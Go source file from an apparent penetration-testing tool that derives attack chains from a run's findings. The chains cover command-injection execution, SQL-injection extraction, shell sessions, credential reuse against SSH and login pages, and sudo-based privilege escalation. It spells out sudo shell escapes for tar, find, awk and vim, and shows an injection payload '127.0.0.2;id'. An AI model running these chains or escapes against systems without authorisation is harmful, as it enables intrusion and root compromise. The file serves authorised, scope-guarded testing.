package chain

import (
	"fmt"
	"net/url"
	"regexp"
	"sort"
	"strings"

	"github.com/dukotah/tyto/internal/state"
)

// CHAIN SYNTHESIS — deriving the ladder instead of hand-writing it.
//
// THE GAP THIS CLOSES. The chain engine can walk five capability tiers, and it
// has been measured doing so. But the ladder it walks is a JSON file somebody
// authored by hand, and that is the whole reason the measured numbers split the
// way they do: driven by a human-written chain the engine reaches 5/5, while the
// same arsenal running unattended stops at foothold. The missing piece was never
// the executor. It was that nothing turned "what this run has already observed"
// into "the next four rungs worth attempting".
//
// Suggest is that piece. It reads the run's own facts — the assets it
// discovered, the findings its adapters reported, the credentials it recovered,
// the capabilities the ledger already holds — and returns a Chain: typed stages
// with preconditions, proof patterns, and declared gains, ready to hand to the
// executor or to an operator for review.
//
// WHAT IT IS NOT, and these are the properties that keep it honest:
//
//   - It PROPOSES. Nothing here grants a capability, writes a finding, or claims
//     anything happened. A suggested stage is a hypothesis, and a hypothesis
//     that is wrong is cheap: the Scope Guard rules on every stage at execution
//     time, a gated stage still waits for a human, and the proof pattern means a
//     stage that does not demonstrate its gain grants nothing. Those three
//     together are why synthesis can afford to be opportunistic.
//   - It invents no targets. Every stage's target is an asset the run already
//     holds or a finding's own target. Synthesis cannot widen scope, because it
//     cannot name anything the run did not already see — and the guard would
//     refuse it anyway.
//   - It keys on TYTO'S OWN finding vocabulary (the titles this repo's adapters
//     mint), not on anything a target said. That coupling is deliberate and
//     local: it is a mapping from "our tool reported this class" to "the tool
//     that would exploit it next". A target cannot steer it by choosing what to
//     say, which matters because finding text is quarantined, untrusted input.
//   - It never proposes a gain the ledger already holds. Re-proving a crossing
//     adds nothing and would make depth look like progress.
//
// THE RULES ARE SMALL ON PURPOSE. Six mappings cover the paths the arsenal can
// actually walk today. A seventh rule with no adapter behind it would be a
// suggestion that always fails, which is worse than no suggestion.

// Facts is what synthesis reads. Every field is optional: Suggest returns an
// empty chain rather than guessing when it has nothing to work from.
type Facts struct {
	// Assets are the run's discovered assets (hosts, services, endpoints).
	Assets []*state.Asset
	// Findings are what the adapters reported.
	Findings []state.Finding
	// Creds are recovered credentials. They are used only to decide WHETHER a
	// credentialed stage is worth proposing and to name the username; the secret
	// is referenced as a ${carried} placeholder, never inlined into the chain —
	// a chain file is an artefact an operator reads, diffs and commits.
	Creds []state.Credential
	// Held is the capability ledger. Stages whose gains are already held are
	// omitted.
	Held *Ledger
	// Armed is the set of tool names this build actually has registered. A
	// proposal naming a tool nobody armed is worse than a shorter proposal: the
	// chain runner refuses a chain with an unknown tool UP FRONT, as a whole, so
	// one unarmed stage discards every other stage with it. Nil means "do not
	// filter", which is what a caller with no registry in hand should pass.
	Armed map[string]bool
}

// SuggestOptions tunes synthesis.
type SuggestOptions struct {
	// ID and Name label the proposed chain.
	ID, Name string
	// MaxStages bounds the proposal (0 = 12). A proposal nobody will read is a
	// proposal nobody will run.
	MaxStages int
	// IncludeHeld proposes stages even when their gain is already in the ledger.
	// Off by default; useful only for re-proving a crossing deliberately.
	IncludeHeld bool
}

// Suggest derives a proposed chain from the run's facts.
//
// The returned chain is in ladder order — recon before foothold before priv-esc
// before lateral before loot — with each stage's Requires wired to the gain of
// the stage it depends on, so the executor's own precondition check skips a
// stage whose prerequisite failed instead of running it into the target.
func Suggest(f Facts, o SuggestOptions) *Chain {
	if o.ID == "" {
		o.ID = "CH-SUGGESTED"
	}
	if o.Name == "" {
		o.Name = "Suggested from the run's own observations"
	}
	max := o.MaxStages
	if max <= 0 {
		max = 12
	}
	held := f.Held
	if held == nil {
		held = NewLedger()
	}

	var stages []*Stage
	seen := map[string]bool{} // dedup by tool+target+op

	add := func(s *Stage) {
		if s == nil || len(stages) >= max {
			return
		}
		if f.Armed != nil && !f.Armed[s.Action.Tool] {
			return
		}
		key := s.Action.Tool + "\x00" + s.Action.Target + "\x00" + s.Action.Params["op"] +
			"\x00" + s.Action.Params["command"]
		if seen[key] {
			return
		}
		// A SESSION-OPEN stage is never skipped for "already held", and the
		// reason is easy to get wrong: the ledger records that this run has
		// PROVED it can hold a session, not that one is open right now. A
		// session is live process state, so a later chain in a later process
		// has to open its own. Skipping it would leave every stage that uses
		// the session naming one that does not exist.
		isSessionOpen := s.Action.Tool == "shellsession" && s.Action.Params["op"] == "open"
		// A stage whose entire gain set is already held proves nothing new.
		if !o.IncludeHeld && !isSessionOpen && len(s.Gains) > 0 {
			fresh := false
			for _, g := range s.Gains {
				if !held.Has(Requirement{Kind: g.Kind, Target: g.Target}) {
					fresh = true
					break
				}
			}
			if !fresh {
				return
			}
		}
		seen[key] = true
		stages = append(stages, s)
	}

	// --- rule 1: a confirmed injection is worth exploiting -------------------
	// webinject reports "Command injection in parameter X" from a differential;
	// cmdexec is the adapter that turns that into captured output.
	for _, fd := range sortedFindings(f.Findings) {
		if !strings.EqualFold(fd.Tool, "webinject") {
			continue
		}
		if !strings.Contains(strings.ToLower(fd.Title), "command injection") {
			continue
		}
		clean := cleanTarget(fd.Target, fd.Param)
		add(&Stage{
			ID:   "s-rce-" + slug(fd.Target),
			Name: "turn the confirmed injection at " + hostOfTarget(fd.Target) + " into captured output",
			Action: StageAction{Tool: "cmdexec", Target: clean,
				// A DIRECTED command, not a bare invocation. Without params.command
				// cmdexec runs its own recon set and its Output is a SUMMARY —
				// "1 parameter(s) with RCE" — which no honest proof pattern can
				// match, so the stage fails having actually proved the RCE. The
				// first synthesis run against the segmented lab hit exactly that.
				// `id` is the right directed command: it is read-only, it is what
				// an operator types first, and its output is the identity the
				// proof pattern checks for.
				Params: map[string]string{"command": "id"},
				Rationale: "webinject proved the parameter is injectable from a response differential; " +
					"cmdexec with a directed command is what makes the impact a client can read"},
			// Generic across unix and Windows, and deliberately not the lab's
			// own strings: an id/uid line, or a Windows identity banner.
			Proof: `(?i)uid=\d+|gid=\d+|nt authority|administrator|\\\\?windows`,
			Gains: []Capability{{Kind: KindCommandExec, Target: hostOfTarget(fd.Target),
				Note: "command execution proven by captured output"}},
		})
	}

	// --- rule 2: an SQL injection is worth extracting ------------------------
	for _, fd := range sortedFindings(f.Findings) {
		low := strings.ToLower(fd.Title)
		if !strings.EqualFold(fd.Tool, "webinject") || !strings.Contains(low, "sql injection") {
			continue
		}
		add(&Stage{
			ID:   "s-sqli-" + slug(fd.Target),
			Name: "extract from the SQL injection at " + hostOfTarget(fd.Target),
			Action: StageAction{Tool: "sqliexploit", Target: cleanTarget(fd.Target, fd.Param),
				Rationale: "an injection a client cannot see the consequence of gets argued with; " +
					"a version string and a row do not"},
			Proof: `(?i)version|database|schema|row|column`,
			Gains: []Capability{{Kind: KindDBRead, Target: hostOfTarget(fd.Target),
				Note: "data returned from the database through the injection"}},
		})
	}

	// --- rule 3: proven command execution is worth holding open --------------
	// A session is the difference between proving RCE and working in it: the
	// inject transport reuses the same hole, so no new access is obtained.
	for _, fd := range sortedFindings(f.Findings) {
		if !strings.EqualFold(fd.Tool, "cmdexec") {
			continue
		}
		if !strings.Contains(strings.ToLower(fd.Title), "remote command execution") {
			continue
		}
		param := paramOf(fd)
		if param == "" {
			continue
		}
		injectURL, ok := injectURLFor(cleanTarget(fd.Target, param), param)
		if !ok {
			continue
		}
		host := hostOfTarget(fd.Target)
		name := "edge-" + slug(host)
		add(&Stage{
			ID:   "s-session-" + slug(host),
			Name: "hold the proven execution open as a session on " + host,
			Action: StageAction{Tool: "shellsession", Target: host,
				Params: map[string]string{
					"op": "open", "session": name, "transport": "inject",
					"inject_url": injectURL,
				},
				Rationale: "the same hole cmdexec already proved, worked as a session: the working " +
					"directory survives between commands, which one-shot execution cannot do"},
			Proof: `(?i)uid=\d+|gid=\d+|nt authority|administrator`,
			Gains: []Capability{{Kind: KindSessionAs, Target: host,
				Note: "an interactive session over the already-proven execution path"}},
		})
		// And the first thing any operator types in a new shell, with the one
		// value worth carrying out of it.
		addEnumAndEscalate(add, host, name)
	}

	// --- rule 4: a disclosed internal host is worth reaching -----------------
	// infoleak mints host/service assets from a status page. Reaching one from
	// the operator's own position is what distinguishes "they told us it exists"
	// from "we got to it".
	if hasFinding(f.Findings, "infoleak") {
		for _, a := range internalTargets(f.Assets) {
			add(&Stage{
				ID:   "s-reach-" + slug(a),
				Name: "reach the disclosed internal service at " + a,
				Action: StageAction{Tool: "httpfetch", Target: a,
					Rationale: "a host named on a status page is a claim; a response from it is a fact"},
				Proof: `(?i)\b(200|301|302|401|403)\b`,
				Gains: []Capability{{Kind: KindNetworkPivot, Target: hostOfTarget(a),
					Note: "a host reached that was known only from a disclosure"}},
			})
		}
	}

	// --- rule 5: a recovered credential is worth using -----------------------
	for _, c := range sortedCreds(f.Creds) {
		if c.Username == "" || c.Target == "" {
			continue
		}
		if !hasSSHService(f.Assets, c.Target) {
			continue
		}
		host := hostOfTarget(c.Target)
		add(&Stage{
			ID:   "s-ssh-" + slug(host),
			Name: fmt.Sprintf("use the recovered credential for %s on %s", c.Username, host),
			Action: StageAction{Tool: "shellsession", Target: host,
				Params: map[string]string{
					"op": "open", "session": "ssh-" + slug(host), "transport": "ssh",
					"user": c.Username,
					// The secret is NOT inlined. A chain file is read, diffed and
					// committed; a password in it is a credential leak with a
					// filename. ${password} is substituted from carried state, or
					// supplied by the operator at run time.
					"password": "${password}",
				},
				Rationale: "a credential the run recovered, used where it belongs — the shortest " +
					"path from a leaked secret to a demonstrated consequence"},
			Proof: `(?i)uid=\d+|gid=\d+`,
			Gains: []Capability{{Kind: KindSessionAs, Subject: c.Username, Target: host,
				Note: "a real shell opened with a credential this run recovered"}},
		})
		addEnumAndEscalate(add, host, "ssh-"+slug(host))
	}

	// --- rule 6: a recovered credential is worth trying on the web auth
	// surfaces this run discovered (item F3) -----------------------------------
	//
	// THIS IS THE RULE THAT MAKES CREDENTIAL REUSE UNPROMPTED. Rule 5 uses a
	// credential where the credential says it belongs (its own host's ssh).
	// This one is the operator move: a credential found in a JS bundle is tried
	// against the login pages the run found, which is the step a human normally
	// makes in their head between "there is a password in app.js" and "the
	// admin panel is open".
	//
	// ONE STAGE PER (CREDENTIAL, SURFACE) PAIR, and that is not a cosmetic
	// choice: it is what keeps the guard's grain right. The surface is the
	// stage's target, so the guard rules on it, the approval prompt names it,
	// and the audit records it — per pair. A single stage that swept every pair
	// would be one verdict covering attempts nobody ruled on.
	//
	// THE SECRET IS NOT IN THE PROPOSAL. The stage names the credential by its
	// non-reversible handle and the adapter resolves the secret from the run's
	// own quarantined store. A chain file is read, diffed and committed; a
	// password in one is a credential leak with a filename.
	//
	// BOUNDED HARD. maxReuseCreds × maxReuseSurfaces is the ceiling on proposed
	// attempts, and the adapter has its own ceiling underneath it. A lockout
	// caused on a client's system is an incident, so the cartesian product is
	// cut on both axes here rather than left to the stage cap.
	surfaces := authSurfaces(f.Assets, f.Findings)
	if len(surfaces) > maxReuseSurfaces {
		surfaces = surfaces[:maxReuseSurfaces]
	}
	reuseCreds := 0
	for _, c := range sortedCreds(f.Creds) {
		if reuseCreds >= maxReuseCreds {
			break
		}
		// Only a username+secret pair can be posted to a login form. A token, a
		// hash, or a secretscan-style redacted secret cannot, and proposing one
		// would be a stage that always fails.
		if c.Kind != state.CredPassword || c.Username == "" || c.Secret == "" ||
			strings.Contains(c.Secret, "*") {
			continue
		}
		reuseCreds++
		for _, s := range surfaces {
			host := hostOfTarget(s)
			add(&Stage{
				ID: "s-credreuse-" + slug(host) + "-" + slug(c.Username),
				Name: fmt.Sprintf("try the recovered credential for %s against the auth surface at %s",
					c.Username, s),
				// Holding the credential is the precondition, and it is a typed
				// fact the ledger derives from the credential store itself — not
				// from any finding's text.
				Requires: []Requirement{{Kind: KindCredentialHeld, Subject: c.Username}},
				Action: StageAction{Tool: "credreuse", Target: s,
					Params: map[string]string{"cred_handle": c.Handle()},
					Rationale: "a credential this run captured, tried where it might work. The " +
						"attempt is two-sided: the credential AND a deliberately-wrong control " +
						"credential, with the verdict read off a resource that is denied without " +
						"a session — so a surface that answers 200 to everything proves nothing"},
				// The proof pattern can only be satisfied by the two-sided
				// verified path through the adapter: it prints CREDREUSE-PROVEN
				// with control=rejected exactly once, for an attempt where the
				// credential reached a protected resource that both the control
				// session and no session were denied. A refutation prints
				// CREDREUSE-REFUTED, which this cannot match.
				Proof: `CREDREUSE-PROVEN\b[^\n]*control=rejected`,
				Gains: []Capability{{Kind: KindSessionAs, Subject: c.Username, Target: host,
					Note: "an authenticated session opened with a credential this run recovered, " +
						"proven against a resource a rejected credential cannot reach"}},
			})
		}
	}

	// ORDER MATTERS MORE THAN IT LOOKS, in two different ways.
	//
	// 1. A chain HALTS at a denial and skips the dependents of a failure, so the
	//    stages that depend on nothing should come first: the first real run put
	//    a foothold attempt ahead of two independent "reach the disclosed
	//    service" stages, it failed, and the operator learned nothing about
	//    either of them.
	// 2. Within the dependent group the order has to be the DEPENDENCY order,
	//    not the alphabet. The second real run proposed "enumerate what this
	//    identity can reach" ahead of "hold the session open" — the stage that
	//    grants the session the first one requires — because "s-enum" sorts
	//    before "s-session". The precondition check would then skip the
	//    enumeration for a capability that was granted one stage later.
	//
	// So: a stable topological order over capability kinds, with independent
	// stages preferred and (tier, id) as the tie-break.
	stages = topoOrder(stages)
	// Stage ids must be unique or the chain will not LOAD — Validate refuses a
	// duplicate, so a proposal with one is a file the operator cannot run. The
	// first real run of this hit exactly that: two disclosed services on the
	// same host produced two stages whose ids both reduced to the host.
	uniqueIDs(stages)
	return &Chain{ID: o.ID, Name: o.Name, Stages: stages}
}

// addEnumAndEscalate proposes the two rungs that always follow a new session:
// read what this identity may do, then use the one thing it may do.
//
// The pair is emitted together because the escalation's command is NOT ours to
// guess — it is carried out of the enumeration. `sudo -n -l` prints the sudoers
// entries for this user, the carry rule lifts the command out of the NOPASSWD
// line, and the escalation stage runs exactly that. A proposal that guessed
// `sudo su` instead would fail on every correctly-configured host and would
// teach the operator nothing about the one that is misconfigured.
//
// The carry pattern is sudoers syntax, not any lab's text: "(root) NOPASSWD:
// /usr/bin/tar" is how sudo prints it everywhere.
func addEnumAndEscalate(add func(*Stage), host, session string) {
	add(&Stage{
		ID:       "s-enum-" + slug(host),
		Name:     "enumerate what this identity can reach on " + host,
		Requires: []Requirement{{Kind: KindSessionAs, Target: host}},
		Action: StageAction{Tool: "shellsession", Target: host,
			Params: map[string]string{"op": "run", "session": session,
				// No `| head`: the session transport already bounds output, so
				// piping through head buys nothing and costs a construct the far
				// side may not have. `-n` is kept and is not optional — a bare
				// `sudo -l` on a real host can block waiting for a password, and
				// a blocked command hangs the session until it times out.
				"command": "id; sudo -n -l"},
			Rationale: "the privilege-escalation path is usually one careless sudoers entry; " +
				"reading it is read-only and is what decides whether a next rung exists"},
		Proof: `(?i)uid=\d+|may run the following|not allowed to run sudo`,
		Carries: []CarryRule{
			// The command the sudoers entry allows, as sudo itself prints it.
			{Name: "sudo_command", Pattern: `NOPASSWD:\s*(\S+)`},
		},
	})
	add(&Stage{
		ID:       "s-privesc-" + slug(host),
		Name:     "use the one command this identity may run as root on " + host,
		Requires: []Requirement{{Kind: KindSessionAs, Target: host}},
		Action: StageAction{Tool: "shellsession", Target: host,
			Params: map[string]string{"op": "run", "session": session,
				"command": "sudo -n ${sudo_command}"},
			Rationale: "the exact command the sudoers entry allows, carried out of the " +
				"enumeration rather than guessed. IF THAT BINARY HAS A KNOWN SHELL ESCAPE, " +
				"this command is the thing to edit before running: tar takes " +
				"--checkpoint=1 --checkpoint-action=exec=/bin/sh, find takes -exec /bin/sh ;, " +
				"awk takes BEGIN{system(\"/bin/sh\")}, vim/less/more take :!/bin/sh, and " +
				"python/perl/ruby take their -c. Running the binary bare proves nothing and " +
				"harms nothing, and the proof pattern demands uid=0 so a wrong guess grants " +
				"no capability. Choosing the escape for the binary in front of you is " +
				"operator judgement, and this proposal does not pretend otherwise"},
		Proof: `uid=0\(root\)|^root$`,
		Gains: []Capability{{Kind: KindPrivilegedExec, Subject: "root", Target: host,
			Note: "execution as root, proven by the identity the command printed"}},
	})
}

// topoOrder sorts stages so that a stage granting a capability comes before any
// stage requiring it, preferring independent stages and breaking ties by tier
// then id so the result is deterministic.
//
// It is a small Kahn pass over capability KINDS rather than stage ids, which is
// the right granularity: a stage requiring command_exec does not care which
// stage grants it, only that one does and that it runs first.
func topoOrder(stages []*Stage) []*Stage {
	grantedBy := map[Kind][]int{}
	for i, s := range stages {
		for _, g := range s.Gains {
			grantedBy[g.Kind] = append(grantedBy[g.Kind], i)
		}
	}
	prereq := map[Kind]bool{}
	for _, s := range stages {
		for _, r := range s.Requires {
			prereq[r.Kind] = true
		}
	}
	independent := func(s *Stage) bool {
		if len(s.Requires) > 0 {
			return false
		}
		for _, g := range s.Gains {
			if prereq[g.Kind] {
				return false
			}
		}
		return true
	}
	// pending[i] = how many stages must run before i can.
	pending := make([]int, len(stages))
	dependents := map[int][]int{}
	for i, s := range stages {
		for _, r := range s.Requires {
			for _, j := range grantedBy[r.Kind] {
				if j == i {
					continue
				}
				pending[i]++
				dependents[j] = append(dependents[j], i)
			}
		}
	}
	less := func(a, b int) bool {
		ia, ib := independent(stages[a]), independent(stages[b])
		if ia != ib {
			return ia
		}
		ta, tb := topTier(stages[a]), topTier(stages[b])
		if ta != tb {
			return ta < tb
		}
		return stages[a].ID < stages[b].ID
	}
	done := make([]bool, len(stages))
	out := make([]*Stage, 0, len(stages))
	for range stages {
		best := -1
		for i := range stages {
			if done[i] || pending[i] > 0 {
				continue
			}
			if best < 0 || less(i, best) {
				best = i
			}
		}
		if best < 0 {
			// A cycle, which the rules cannot currently produce. Emit the rest
			// in sort order rather than dropping stages on the floor.
			rest := []int{}
			for i := range stages {
				if !done[i] {
					rest = append(rest, i)
				}
			}
			sort.SliceStable(rest, func(x, y int) bool { return less(rest[x], rest[y]) })
			for _, i := range rest {
				out = append(out, stages[i])
			}
			return out
		}
		done[best] = true
		out = append(out, stages[best])
		for _, d := range dependents[best] {
			pending[d]--
		}
	}
	return out
}

// uniqueIDs makes every stage id distinct in place, keeping the first and
// numbering later collisions. Stage ids are referenced by Requires only through
// capabilities, never by id, so renumbering is safe.
func uniqueIDs(stages []*Stage) {
	seen := map[string]int{}
	for _, s := range stages {
		n := seen[s.ID]
		seen[s.ID] = n + 1
		if n > 0 {
			s.ID = fmt.Sprintf("%s-%d", s.ID, n+1)
		}
	}
}

// topTier is the highest tier a stage claims, used only for ordering. A stage
// with no gains (an enumeration step) sorts with the tier it depends on.
func topTier(s *Stage) Tier {
	best := TierNone
	for _, g := range s.Gains {
		if t, _ := TierOf(g.Kind); t > best {
			best = t
		}
	}
	if best == TierNone {
		for _, r := range s.Requires {
			if t, _ := TierOf(r.Kind); t > best {
				best = t
			}
		}
	}
	return best
}

func sortedFindings(in []state.Finding) []state.Finding {
	out := append([]state.Finding(nil), in...)
	sort.SliceStable(out, func(i, j int) bool {
		if out[i].Target != out[j].Target {
			return out[i].Target < out[j].Target
		}
		return out[i].Title < out[j].Title
	})
	return out
}

func sortedCreds(in []state.Credential) []state.Credential {
	out := append([]state.Credential(nil), in...)
	sort.SliceStable(out, func(i, j int) bool {
		if out[i].Target != out[j].Target {
			return out[i].Target < out[j].Target
		}
		return out[i].Username < out[j].Username
	})
	return out
}

func hasFinding(in []state.Finding, tool string) bool {
	for _, f := range in {
		if strings.EqualFold(f.Tool, tool) {
			return true
		}
	}
	return false
}

// internalTargets are the service/host assets that were DISCLOSED rather than
// directly probed — the ones a disclosure named. They are returned as URLs
// because httpfetch takes one.
func internalTargets(assets []*state.Asset) []string {
	// A service with a port is a better proposal than the bare host it sits on:
	// the port is where the thing actually answers. So services are collected
	// first and a host is only proposed when nothing more specific covers it —
	// otherwise one disclosed host yields two stages that reach the same place,
	// and the second one is noise in a file an operator has to read.
	covered := map[string]bool{}
	var services, hosts []string
	for _, a := range assets {
		if a == nil || !strings.Contains(strings.ToLower(a.FoundBy), "infoleak") {
			continue
		}
		switch a.Type {
		case "service":
			hostport := strings.TrimPrefix(a.Value, "http://")
			if port := a.Attrs["port"]; port != "" && !strings.Contains(hostport, ":") {
				hostport += ":" + port
			}
			covered[hostOfTarget(hostport)] = true
			services = append(services, "http://"+hostport)
		case "host":
			hosts = append(hosts, a.Value)
		}
	}
	out := services
	for _, h := range hosts {
		if covered[hostOfTarget(h)] {
			continue
		}
		out = append(out, "http://"+h)
	}
	sort.Strings(out)
	return dedup(out)
}

func hasSSHService(assets []*state.Asset, target string) bool {
	host := hostOfTarget(target)
	for _, a := range assets {
		if a == nil || a.Type != "service" {
			continue
		}
		if !strings.EqualFold(a.Attrs["service"], "ssh") {
			continue
		}
		if hostOfTarget(a.Value) == host {
			return true
		}
	}
	return false
}

// paramOf resolves which parameter a finding is about.
//
// Finding.Param is the structured answer and most adapters leave it empty,
// putting the parameter in the TITLE instead ("Remote command execution via
// parameter host"). That is tyto's own vocabulary, minted by tyto's own
// adapters, so reading it here is local coupling and not trust in anything a
// target said — and without it the session rule never fires on a real run,
// which is precisely what happened the first time.
// The pattern requires tyto's actual phrasing ("in parameter X" / "via
// parameter X") rather than the bare word, so prose that merely mentions a
// parameter cannot be mistaken for a parameter name.
var paramInTitle = regexp.MustCompile(`(?i)\b(?:in|via)\s+parameter\s+([A-Za-z0-9_.\[\]-]+)`)

func paramOf(fd state.Finding) string {
	if p := strings.TrimSpace(fd.Param); p != "" {
		return p
	}
	if m := paramInTitle.FindStringSubmatch(fd.Title); m != nil {
		return strings.Trim(m[1], ".,;:")
	}
	return ""
}

// Bounds on credential reuse (rule 6). Two axes, both small: the number of
// credentials tried and the number of surfaces they are tried against. The
// product is the most attempts synthesis will ever propose, and the adapter
// enforces its own per-surface ceiling underneath it.
const (
	maxReuseCreds    = 3
	maxReuseSurfaces = 2
)

// authPathRe is TYTO'S OWN closed list of path names that mean "this is where
// you authenticate". It is a list of words this repo chose, matched against the
// path of an asset the run already discovered — synthesis still cannot name
// anything new, and a target cannot steer it by what it SAYS, only by what it
// serves at a path the crawler already recorded.
var authPathRe = regexp.MustCompile(`(?i)(^|/)(login|log-in|signin|sign-in|logon|auth|session|sso|admin|administrator|wp-login\.php|user/login|account/login)(/|$|\.)`)

// loginPathRe is the narrower set: a path that is the login ITSELF rather than
// the area behind it. Used only for ordering, so the credential is posted to
// /admin/login before /admin/console.
var loginPathRe = regexp.MustCompile(`(?i)(^|/)(login|log-in|signin|sign-in|logon|sso|auth)(/|$|\.)`)

// passwordParamRe recognises a password field in the typed parameter list OUR
// OWN miners attached to an endpoint asset (jsmine's Attrs["params"]). This is
// the strong signal: a form that takes a password is an authentication surface
// whatever its path is called.
var passwordParamRe = regexp.MustCompile(`(?i)(^|,)\s*(pass|passwd|password|pwd|user_password)\s*(,|$)`)

// authSurfaces picks the web authentication surfaces a credential is worth
// trying against, out of the assets the run already holds.
//
// Ordering is deterministic and is not arbitrary: a surface whose typed
// parameter list contains a password field comes first (a form that takes a
// password IS a login), then a path that names a login, then anything else
// behind an auth-shaped path, then lexicographic. The findings are read only to
// prefer a host an adapter has already said something about — never to invent a
// surface.
func authSurfaces(assets []*state.Asset, _ []state.Finding) []string {
	type cand struct {
		url     string
		hasPass bool
		isLogin bool
	}
	var cands []cand
	seen := map[string]bool{}
	for _, a := range assets {
		if a == nil {
			continue
		}
		v := strings.TrimSpace(a.Value)
		if v == "" || !strings.Contains(v, "://") {
			continue
		}
		u, err := url.Parse(v)
		if err != nil || u.Host == "" || u.Path == "" || u.Path == "/" {
			continue
		}
		// The surface is the endpoint itself, with any probe parameters dropped:
		// a login is POSTed to, and a query string an injection tool attached is
		// not part of its identity.
		clean := u.Scheme + "://" + u.Host + u.Path
		if seen[clean] {
			continue
		}
		hasPass := passwordParamRe.MatchString(a.Attrs["params"])
		if !hasPass && !authPathRe.MatchString(u.Path) {
			continue
		}
		seen[clean] = true
		cands = append(cands, cand{url: clean, hasPass: hasPass,
			isLogin: loginPathRe.MatchString(u.Path)})
	}
	sort.SliceStable(cands, func(i, j int) bool {
		if cands[i].hasPass != cands[j].hasPass {
			return cands[i].hasPass
		}
		if cands[i].isLogin != cands[j].isLogin {
			return cands[i].isLogin
		}
		return cands[i].url < cands[j].url
	})
	out := make([]string, 0, len(cands))
	for _, c := range cands {
		out = append(out, c.url)
	}
	return out
}

// cleanTarget strips a PROBE PAYLOAD out of the parameter a finding was made
// on, so the next stage gets a parameterized endpoint rather than one that
// already carries somebody else's injection.
//
// This was the first thing the first real run of synthesis got wrong, and it is
// obvious in hindsight: webinject's finding Target is the URL it PROBED WITH, so
// it reads /diag?host=127.0.0.2%3Bid — the payload is in it. Handing that to
// cmdexec means appending a second payload to a value that already ends in one,
// and the stage fails for a reason that has nothing to do with the target.
//
// The parameter's value is replaced with a benign one rather than removed: the
// vulnerable code path usually needs the parameter PRESENT to reach the sink at
// all, and an adapter needs it present to have something to inject into.
func cleanTarget(target, param string) string {
	u, err := url.Parse(target)
	if err != nil || u.Host == "" {
		return target
	}
	q := u.Query()
	if len(q) == 0 {
		return target
	}
	// When the finding names the parameter, clean that one. When it does NOT —
	// and most adapters do not, because the parameter is in the title rather
	// than the Param field — clean every parameter. Stripping a payload out of
	// a value that never had one is a no-op, so the broad pass costs nothing
	// and the narrow pass would have silently done nothing at all. That was the
	// bug: the first synthesis run proposed /diag?host=127.0.0.2%3Bid because
	// Param was empty and cleaning was skipped.
	if param != "" {
		if _, ok := q[param]; ok {
			q.Set(param, stripPayload(q.Get(param)))
			u.RawQuery = q.Encode()
			return u.String()
		}
	}
	for k := range q {
		q.Set(k, stripPayload(q.Get(k)))
	}
	u.RawQuery = q.Encode()
	return u.String()
}

// stripPayload keeps the LEGITIMATE part of a parameter value and drops the
// injected part: everything from the first shell metacharacter onward.
//
// Keeping the prefix matters and is not cosmetic. The value the application
// expects is usually what gets the request as far as the sink — /diag?host=
// reaches a shell-out because it looks like a host — so "127.0.0.2;id" becomes
// "127.0.0.2" rather than a bare placeholder. The next stage then sends the
// request the application would accept, with its own payload appended, which is
// the same shape that found the hole.
func stripPayload(v string) string {
	cut := len(v)
	for _, sep := range []string{";", "&", "|", "`", "$(", "\n", "\r", "%3B", "%26", "%7C"} {
		if i := strings.Index(strings.ToLower(v), strings.ToLower(sep)); i >= 0 && i < cut {
			cut = i
		}
	}
	out := strings.TrimSpace(v[:cut])
	if out == "" {
		// Nothing legitimate survived, so the parameter has to carry something
		// inert: an adapter needs it present to have anything to inject into,
		// and the sink usually needs it present to be reached at all.
		return "1"
	}
	return out
}

// injectURLFor builds the inject transport's URL from the endpoint cmdexec
// proved and the parameter it proved it on: the parameter's existing value is
// kept and the marker appended, so the vulnerable code path behaves as it did
// when the hole was found.
func injectURLFor(target, param string) (string, bool) {
	u, err := url.Parse(target)
	if err != nil || u.Host == "" {
		return "", false
	}
	q := u.Query()
	if _, ok := q[param]; !ok {
		return "", false
	}
	val := q.Get(param)
	q.Set(param, val+"TYTOCMD")
	u.RawQuery = decodeMarker(q.Encode())
	return u.String(), true
}

// decodeMarker undoes the percent-encoding of the marker itself: the inject
// transport looks for the literal TYTOCMD in the URL it is handed.
func decodeMarker(raw string) string {
	return strings.ReplaceAll(raw, url.QueryEscape("TYTOCMD"), "TYTOCMD")
}

// hostOfTarget reduces a target string (a URL, a host:port or a bare host) to
// its host. capability.go already has a hostOf for an *Asset; this is the
// string form, named apart so neither shadows the other.
func hostOfTarget(target string) string {
	t := strings.TrimSpace(target)
	if t == "" {
		return ""
	}
	if strings.Contains(t, "://") {
		if u, err := url.Parse(t); err == nil && u.Hostname() != "" {
			return u.Hostname()
		}
	}
	if i := strings.Index(t, "/"); i > 0 {
		t = t[:i]
	}
	if i := strings.LastIndex(t, ":"); i > 0 {
		t = t[:i]
	}
	return t
}

// slug makes a stable, readable stage-id fragment out of a target.
func slug(v string) string {
	v = strings.ToLower(hostOfTarget(v))
	var b strings.Builder
	for _, r := range v {
		switch {
		case r >= 'a' && r <= 'z', r >= '0' && r <= '9':
			b.WriteRune(r)
		default:
			b.WriteByte('-')
		}
	}
	s := strings.Trim(b.String(), "-")
	if s == "" {
		return "target"
	}
	return s
}

func dedup(in []string) []string {
	seen := map[string]bool{}
	out := make([]string, 0, len(in))
	for _, v := range in {
		if v == "" || seen[v] {
			continue
		}
		seen[v] = true
		out = append(out, v)
	}
	return out
}
